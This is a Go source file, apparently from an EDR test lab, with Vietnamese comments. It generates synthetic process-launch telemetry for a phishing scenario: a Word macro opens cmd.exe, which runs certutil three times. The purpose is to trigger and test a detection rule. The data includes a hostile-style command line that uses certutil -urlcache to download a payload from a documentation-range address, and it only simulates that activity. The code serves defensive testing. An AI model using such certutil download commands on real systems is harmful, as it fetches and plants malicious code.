package agentsim

import (
	"context"
	"fmt"
	"time"

	"google.golang.org/protobuf/proto"

	uplinkv1 "github.com/duongbui234/edr-server-go/gen/edr/lab/uplink/v1"
)

// certutilAttempts là số lần chạy certutil của kịch bản: ba sự kiện phải gộp thành
// một cảnh báo có số lần 3 (LLD 06.16 mục 13).
const certutilAttempts = 3

// CertutilRecords sinh ba bản ghi TelemetryItemV1 của kịch bản certutil trên KT-05,
// đã mã hoá protobuf: một người chạy certutil -urlcache ba lần để tải cùng một tệp.
// certutil là công cụ chứng chỉ có sẵn của Windows, kẻ tấn công hay mượn nó để tải mã
// độc. Luật mẫu của Detection engine bắt đúng các sự kiện này.
//
// Không nhận tham số nào: giờ phát sinh cố định như KT05Records, nên mọi lần chạy cho
// cùng byte và ba sự kiện luôn nằm trong một cửa sổ gộp, kể cả khi lab chạy đúng lúc
// cửa sổ của ngày hôm nay vừa đổi. Địa chỉ tải nằm trong dải tài liệu (RFC 5737),
// không trỏ tới máy thật.
//
// Trả ba bản ghi theo thứ tự thời gian; lỗi khi mã hoá lỗi.
func CertutilRecords() ([][]byte, error) {
	items := make([][]byte, 0, certutilAttempts)
	cmdBorn := certutilBorn(certutilParents[len(certutilParents)-1]) // cmd.exe cuối chuỗi chạy certutil.
	for n := range certutilAttempts {
		at := kt05Epoch.Add(time.Duration(n*5) * time.Second).UnixMilli()
		// Mỗi lần chạy một tiến trình riêng, cùng một cửa sổ cmd.exe (PID 4000).
		item, err := certutilLaunch(at, uint32(4100+n*4), 4000, cmdBorn, `C:\Windows\System32\certutil.exe`, // #nosec G115 -- ba giá trị nhỏ.
			`certutil.exe -urlcache -split -f http://192.0.2.77/update.bin C:\Users\Public\update.bin`)
		if err != nil {
			return nil, err
		}
		items = append(items, item)
	}
	return items, nil
}

// certutilParent là một tiến trình của chuỗi đã dẫn tới certutil.
type certutilParent struct {
	before    time.Duration // Ra đời trước lần certutil đầu từng này.
	pid       uint32        // PID của tiến trình.
	parentPid uint32        // PID của tiến trình đã tạo ra nó.
	image     string        // Tệp chạy.
	cmdLine   string        // Dòng lệnh; không chứa "certutil", để luật mẫu không khớp thêm.
}

// certutilParents: người dùng mở một tệp Word đính kèm trong thư, macro của nó mở cmd.exe
// rồi cmd.exe chạy certutil. Cha của explorer.exe (userinit.exe, PID 2800) đã kết thúc từ
// lúc đăng nhập và không được gửi, nên cây tiến trình nói thiếu ở đó, như trên máy thật.
var certutilParents = []certutilParent{
	{before: 10 * time.Minute, pid: 3120, parentPid: 2800, image: `C:\Windows\explorer.exe`, cmdLine: `C:\Windows\Explorer.EXE`},
	{before: 5 * time.Minute, pid: 3688, parentPid: 3120, image: `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`,
		cmdLine: `"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\ketoan01\Downloads\hoa-don.docm"`},
	{before: 30 * time.Second, pid: 4000, parentPid: 3688, image: `C:\Windows\System32\cmd.exe`, cmdLine: `C:\Windows\System32\cmd.exe`},
}

// certutilBorn là giờ tạo (mili giây UTC) của một tiến trình trong chuỗi cha, cũng là giờ phát
// sinh của sự kiện khởi chạy nó.
func certutilBorn(parent certutilParent) int64 {
	return kt05Epoch.Add(-parent.before).UnixMilli()
}

// CertutilParentRecords sinh sự kiện khởi chạy của chuỗi cha quanh certutil (LLD 9.9 mục 9),
// theo thứ tự cha trước con, cùng khuôn và cùng giờ cố định như CertutilRecords.
//
// Trả ba bản ghi; lỗi khi mã hoá lỗi.
func CertutilParentRecords() ([][]byte, error) {
	items := make([][]byte, 0, len(certutilParents))
	parentBorn := int64(0) // Cha của explorer.exe không được gửi: không biết giờ tạo của nó.
	for _, parent := range certutilParents {
		at := certutilBorn(parent)
		item, err := certutilLaunch(at, parent.pid, parent.parentPid, parentBorn, parent.image, parent.cmdLine)
		if err != nil {
			return nil, err
		}
		items = append(items, item)
		parentBorn = at
	}
	return items, nil
}

// certutilLaunch mã hoá một sự kiện khởi chạy tiến trình của kịch bản certutil. at là giờ phát
// sinh và giờ tạo; parentBorn là giờ tạo của tiến trình cha, 0 khi không biết.
func certutilLaunch(at int64, pid, parentPid uint32, parentBorn int64, image, cmdLine string) ([]byte, error) {
	item, err := proto.MarshalOptions{Deterministic: true}.Marshal(&uplinkv1.TelemetryItemV1{
		EventTimeUnixMs: at,
		Body: &uplinkv1.TelemetryItemV1_Process{Process: &uplinkv1.ProcessActivityV1{
			Operation:         uplinkv1.ProcessActivityV1_OPERATION_LAUNCH, // Khởi chạy: activity_id 1 mà luật đòi.
			Pid:               pid,                                         // PID của tiến trình này.
			ParentPid:         parentPid,                                   // Nối cây tiến trình: PID của tiến trình đã tạo ra nó.
			CreatedTimeUnixMs: at,                                          // Phân biệt hai tiến trình dùng chung một PID.
			// Giờ tạo của cha: cây nối đúng cha kể cả khi PID của cha đã được dùng lại.
			ParentCreatedTimeUnixMs: parentBorn,
			Image:                   &uplinkv1.FileObservationV1{Path: image}, // Tệp chạy.
			CmdLine:                 cmdLine,                                  // Dòng lệnh mà luật so.
			Account:                 `KT05\ketoan01`,                          // Người dùng đang đăng nhập.
		}},
	})
	if err != nil {
		return nil, fmt.Errorf("mã hoá bản ghi certutil: %w", err)
	}
	return item, nil
}

// RunCertutil chạy kịch bản certutil: đăng ký nếu chưa, xếp chuỗi cha của
// CertutilParentRecords rồi ba bản ghi của CertutilRecords vào hàng đợi, gửi tới khi nhận
// Ack. Cả sáu đi trong một lô; chỉ ba lần certutil khớp luật mẫu.
//
// Chạy lại trên cùng tệp trạng thái là ba lần tấn công mới: số thứ tự khác nên
// event_id khác, dù nội dung giống hệt.
//
// Tham số, báo cáo và lỗi như RunKT05.
func RunCertutil(ctx context.Context, cfg Config, st *State) (KT05Report, error) {
	items, err := CertutilParentRecords()
	if err != nil {
		return KT05Report{}, err
	}
	attempts, err := CertutilRecords()
	if err != nil {
		return KT05Report{}, err
	}
	return sendTelemetry(ctx, cfg, st, append(items, attempts...))
}
